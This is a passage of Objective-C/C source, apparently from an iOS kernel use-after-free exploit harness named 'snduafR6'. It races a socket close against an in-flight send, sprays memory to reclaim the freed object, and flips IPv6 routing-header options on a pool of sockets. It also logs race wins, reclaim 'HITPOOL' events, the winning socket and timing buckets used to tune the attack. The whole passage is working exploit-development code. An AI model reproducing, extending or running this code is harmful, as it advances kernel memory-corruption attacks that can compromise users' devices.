            [[ProbeLog shared] log:@"snduafR6: closer STUCK seq=%d round=%llu fd=%d delay=%lluns",
                myseq, rounds, u, (unsigned long long)delay_ns];
            break;
        }
        uint64_t tc0 = atomic_load_explicit(&g_c0_ns, memory_order_relaxed);
        uint64_t tc1 = atomic_load_explicit(&g_c1_ns, memory_order_relaxed);
        uint64_t tc2 = atomic_load_explicit(&g_c2_ns, memory_order_relaxed);
        int cerr = atomic_load_explicit(&g_closer_errno, memory_order_relaxed);
        int sok = atomic_load_explicit(&g_spray_ok, memory_order_relaxed);

        double send_us = (double)(tret - tsig) / 1000.0;
        double close_us = (double)(tc1 - tc0) / 1000.0;
        double spray_us = (tc2 >= tc1) ? (double)(tc2 - tc1) / 1000.0 : 0.0;
        int is_inside = (tc1 <= tret);
        if (is_inside) inside++;
        if (cerr != 0) {
            close_err++;
            if (close_err <= 8) {
                [[ProbeLog shared] log:@"snduafR6: close errno=%d(%s) round=%llu fd=%d",
                    cerr, strerror(cerr), rounds, u];
            }
            close(u);
        }
        struct snd_bstat *st = &bs[bidx];
        st->n++;
        if (is_inside) st->inside++;
        if (s1 != 1024 || s2 != 1024) st->send_err++;
        if (cerr != 0) st->close_err++;
        st->cb[snd_cbucket(close_us)]++;
        st->sum_send_us += (uint64_t)send_us;
        st->sum_close_us += (uint64_t)close_us;
        cb_all[snd_cbucket(close_us)]++;
        spray_ok_sum += (uint64_t)(sok > 0 ? sok : 0);
        spray_n++;
        if (sok <= 0) spray_zero++;

        usleep(250);
        struct snd_rx6count rc;
        snd_rx6_drain(rx, &rc);
        rx1 += (uint64_t)rc.rec1;
        rx1_h55 += (uint64_t)rc.rec1_h55;
        rx1_h77 += (uint64_t)rc.rec1_h77;
        rx1_hoth += (uint64_t)rc.rec1_hother;
        rx1_t42 += (uint64_t)rc.rec1_t42;
        rx1_t77 += (uint64_t)rc.rec1_t77;
        rx1_tother += (uint64_t)rc.rec1_tother;
        rx2 += (uint64_t)rc.rec2;
        rx2_t42 += (uint64_t)rc.rec2_t42;
        rx2_t77 += (uint64_t)rc.rec2_t77;
        rx2_tother += (uint64_t)rc.rec2_tother;
        rx1_rth += (uint64_t)rc.rec1_rthdr;
        rx2_rth += (uint64_t)rc.rec2_rthdr;
        rxother += (uint64_t)rc.other;
        rx1_hpool += (uint64_t)rc.rec1_tpool;
        for (int k = 0; k < rc.rec1_pool_n; k++) {
            int idx = rc.rec1_pool_idx[k];
            if (idx >= 0 && idx < SND_POOL_N) hpfds[idx]++;
        }
        if (rc.rec1_tpool > 0 && rc.rec1_pool_n > 0) {
            int w = atomic_load_explicit(&g_flip_winner_fd, memory_order_relaxed);
            if (w < 0) atomic_store_explicit(&g_flip_winner_fd, rc.rec1_pool_idx[0], memory_order_relaxed);
            if (hitpool_logged < 40) {
                hitpool_logged++;
                [[ProbeLog shared] log:@"snduafR6: HITPOOL round=%llu delay=%.1fus cstart=%+.1f cend=%+.1f send=%.1fus close=%.1fus spray=%.1fus sok=%d r1=%d t42=%d t77=%d tpool=%d toth=%d poolfd=%d ptclass=%d r2=%d s2h=%d s2t=%d hbh=%d r1rth=%d",
                    rounds, (double)delay_ns / 1000.0,
                    ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                    send_us, close_us, spray_us, sok, rc.rec1, rc.rec1_t42, rc.rec1_t77, rc.rec1_tpool,
                    rc.rec1_tother, rc.rec1_pool_idx[0], rc.rec1_tpool_val,
                    rc.rec2, rc.rec2_hlim, rc.rec2_tclass, rc.rec1_hbhcmsg, rc.rec1_rthdr];
            }
        }

        if (rc.rec1 == 0 && rc.rec2 > 0 && r2only_logged < 40) {
            r2only_logged++;
            [[ProbeLog shared] log:@"snduafR6: R2ONLY round=%llu delay=%.1fus cstart=%+.1f cend=%+.1f send=%.1fus close=%.1fus spray=%.1fus sok=%d r1=%d r2=%d r2t=%d r2h=%d (hit opt dropped; rthrdr=%d)",
                rounds, (double)delay_ns / 1000.0,
                ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                send_us, close_us, spray_us, sok, rc.rec1, rc.rec2, rc.rec2_tclass, rc.rec2_hlim,
                rc.rec2_rthdr];
        }
        if ((rc.rec1_rthdr > 0 || rc.rec2_rthdr > 0) && rth_logged < 40) {
            rth_logged++;
            [[ProbeLog shared] log:@"snduafR6: RTHSEEN round=%llu delay=%.1fus r1=%d t77=%d r1rth=%d r1len=%d r1b=%02x%02x%02x%02x r2rth=%d r2len=%d r2b=%02x%02x%02x%02x",
                rounds, (double)delay_ns / 1000.0, rc.rec1, rc.rec1_t77, rc.rec1_rthdr, rc.r1_rth_len,
                (unsigned)rc.r1_rth_h[0], (unsigned)rc.r1_rth_h[1], (unsigned)rc.r1_rth_h[2], (unsigned)rc.r1_rth_h[3],
                rc.rec2_rthdr, rc.r2_rth_len,
                (unsigned)rc.r2_rth_h[0], (unsigned)rc.r2_rth_h[1], (unsigned)rc.r2_rth_h[2], (unsigned)rc.r2_rth_h[3]];
        }
        if (rc.rec1_t77 > 0 && hit77_logged < 40) {
            hit77_logged++;
            [[ProbeLog shared] log:@"snduafR6: HIT77 round=%llu delay=%.1fus cstart=%+.1f cend=%+.1f send=%.1fus close=%.1fus spray=%.1fus sok=%d r1=%d t42=%d t77=%d toth=%d s1t=%d,%d,%d s1h=%d,%d,%d r2=%d s2t=%d s2h=%d r1rth=%d r1len=%d r1b=%02x%02x%02x%02x",
                rounds, (double)delay_ns / 1000.0,
                ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                send_us, close_us, spray_us, sok, rc.rec1, rc.rec1_t42, rc.rec1_t77, rc.rec1_tother,
                rc.s1_n > 0 ? rc.s1_t[0] : -1, rc.s1_n > 1 ? rc.s1_t[1] : -1, rc.s1_n > 2 ? rc.s1_t[2] : -1,
                rc.s1_n > 0 ? rc.s1_h[0] : -1, rc.s1_n > 1 ? rc.s1_h[1] : -1, rc.s1_n > 2 ? rc.s1_h[2] : -1,
                rc.rec2, rc.rec2_tclass, rc.rec2_hlim, rc.rec1_rthdr, rc.r1_rth_len,
                (unsigned)rc.r1_rth_h[0], (unsigned)rc.r1_rth_h[1], (unsigned)rc.r1_rth_h[2], (unsigned)rc.r1_rth_h[3]];
        }
        if (rc.rec1_tother > 0 && toth_logged < 40) {
            for (int k = 0; k < rc.oth_n && toth_logged < 40; k++) {
                toth_logged++;
                [[ProbeLog shared] log:@"snduafR6: TOTH round=%llu delay=%.1fus cstart=%+.1f cend=%+.1f send=%.1fus close=%.1fus spray=%.1fus sok=%d r1=%d hlim=%d tclass=%d r2=%d r2h=%d r2t=%d",
                    rounds, (double)delay_ns / 1000.0,
                    ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                    send_us, close_us, spray_us, sok, rc.rec1, rc.oth_h[k], rc.oth_t[k],
                    rc.rec2, rc.rec2_hlim, rc.rec2_tclass];
            }
        }
        if (detail_logs < 40) {
            detail_logs++;
            [[ProbeLog shared] log:@"snduafR6: r=%llu delay=%.1fus send=%.1fus cstart=%+.1f cend=%+.1f close=%.1fus spray=%.1fus sok=%d r1=%d h55=%d h77=%d hoth=%d t42=%d t77=%d toth=%d s1h=%d,%d,%d s1t=%d,%d,%d r2=%d s2h=%d s2t=%d",
                rounds, (double)delay_ns / 1000.0, send_us,
                ((double)tc0 - (double)tsig) / 1000.0, ((double)tc1 - (double)tsig) / 1000.0,
                close_us, spray_us, sok, rc.rec1, rc.rec1_h55, rc.rec1_h77, rc.rec1_hother,
                rc.rec1_t42, rc.rec1_t77, rc.rec1_tother,
                rc.s1_n > 0 ? rc.s1_h[0] : -1, rc.s1_n > 1 ? rc.s1_h[1] : -1, rc.s1_n > 2 ? rc.s1_h[2] : -1,
                rc.s1_n > 0 ? rc.s1_t[0] : -1, rc.s1_n > 1 ? rc.s1_t[1] : -1, rc.s1_n > 2 ? rc.s1_t[2] : -1,
                rc.rec2, rc.rec2_hlim, rc.rec2_tclass];
        }

        /* Stop the RTHDR flipper for this round and wait until it is out of the
         * pool sockets before the next round resets their options. */
        if (atomic_load_explicit(&g_flip_req, memory_order_acquire) == myseq) {
            atomic_store_explicit(&g_flip_stop, myseq, memory_order_release);
            uint64_t q0 = snd_now_ns();
            while (atomic_load_explicit(&g_flip_quiesce, memory_order_acquire) != myseq) {
                if (snd_now_ns() - q0 > 20000000ull) break;
                snd_pause();
            }
        }

        rounds++;
        double tn = snd_now_s();
        if (tn - t_last_log >= 1.0) {
            t_last_log = tn;
            [[ProbeLog shared] log:@"snduafR6: t=%.0fs rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu spray_avg=%.1f spray_zero=%llu rbad=%llu rx1=%llu h55=%llu h77=%llu hoth=%llu t42=%llu t77=%llu toth=%llu rx2=%llu r2t42=%llu r2t77=%llu r2toth=%llu r1rth=%llu r2rth=%llu rxother=%llu hpool=%llu | close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu",
                tn - t_start, rounds, token_fail, send_fail, close_err, inside,
                spray_n ? (double)spray_ok_sum / (double)spray_n : 0.0, spray_zero, reset_bad,
                rx1, rx1_h55, rx1_h77, rx1_hoth, rx1_t42, rx1_t77, rx1_tother,
                rx2, rx2_t42, rx2_t77, rx2_tother, rx1_rth, rx2_rth, rxother, rx1_hpool,
                cb_all[0], cb_all[1], cb_all[2], cb_all[3], cb_all[4]];
            snd_write_last([NSString stringWithFormat:@"snduafR6: t=%.0fs rounds=%llu rx1=%llu t42=%llu t77=%llu toth=%llu hpool=%llu rx2=%llu",
                tn - t_start, rounds, rx1, rx1_t42, rx1_t77, rx1_tother, rx1_hpool, rx2]);
        }
    }

    atomic_store(&g_spray_mode, 0);
    atomic_store(&g_closer_stop, 1);
    atomic_fetch_add(&g_closer_req, 1);
    pthread_join(cth, NULL);
    if (fth_ok) {
        atomic_store(&g_flip_stop, 0x7fffffff);
        int lastreq = atomic_load_explicit(&g_flip_req, memory_order_acquire);
        uint64_t q0 = snd_now_ns();
        while (atomic_load_explicit(&g_flip_quiesce, memory_order_acquire) != lastreq) {
            /* flipper may have exited early via g_closer_stop; bounded wait */
            if (snd_now_ns() - q0 > 5000000ull) break;
            snd_pause();
        }
        pthread_join(fth, NULL);
    }

    [[ProbeLog shared] log:@"snduafR6: done rounds=%llu tfail=%llu sfail=%llu cerr=%llu inside=%llu stuck=%llu spray_avg=%.1f spray_zero=%llu rbad=%llu rx1=%llu h55=%llu h77=%llu hoth=%llu t42=%llu t77=%llu toth=%llu rx2=%llu r2t42=%llu r2t77=%llu r2toth=%llu r1rth=%llu r2rth=%llu rxother=%llu hpool=%llu",
        rounds, token_fail, send_fail, close_err, inside, stuck,
        spray_n ? (double)spray_ok_sum / (double)spray_n : 0.0, spray_zero, reset_bad,
        rx1, rx1_h55, rx1_h77, rx1_hoth, rx1_t42, rx1_t77, rx1_tother,
        rx2, rx2_t42, rx2_t77, rx2_tother, rx1_rth, rx2_rth, rxother, rx1_hpool];
    [[ProbeLog shared] log:@"snduafR6: hpfds fd0=%llu fd1=%llu fd2=%llu fd3=%llu fd4=%llu fd5=%llu fd6=%llu fd7=%llu fd8=%llu fd9=%llu fd10=%llu fd11=%llu fd12=%llu fd13=%llu fd14=%llu fd15=%llu winner=%d",
        hpfds[0], hpfds[1], hpfds[2], hpfds[3], hpfds[4], hpfds[5], hpfds[6], hpfds[7],
        hpfds[8], hpfds[9], hpfds[10], hpfds[11], hpfds[12], hpfds[13], hpfds[14], hpfds[15],
        atomic_load_explicit(&g_flip_winner_fd, memory_order_relaxed)];
    for (int i = 0; i < nb; i++) {
        struct snd_bstat *st = &bs[i];
        if (!st->n) continue;
        [[ProbeLog shared] log:@"snduafR6: bucket6 %d delay~%llu-%lluus n=%llu inside=%llu sfail=%llu cerr=%llu close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu avg_send=%.1f avg_close=%.1f",
            i, (unsigned long long)(lo_us + (uint64_t)i * step_us),
            (unsigned long long)(lo_us + (uint64_t)(i + 1) * step_us),
            st->n, st->inside, st->send_err, st->close_err,
            st->cb[0], st->cb[1], st->cb[2], st->cb[3], st->cb[4],
            st->n ? (double)st->sum_send_us / (double)st->n : 0.0,
            st->n ? (double)st->sum_close_us / (double)st->n : 0.0];
    }
    for (int i = 0; i < SND_POOL_N; i++) {
        if (g_pool_fds[i] >= 0) close(g_pool_fds[i]);
    }
    snd_write_last(@"snduafR6: done");
    close(rx);
    close(kfd);
    [[ProbeLog shared] log:@"snduafR6: end"];
}
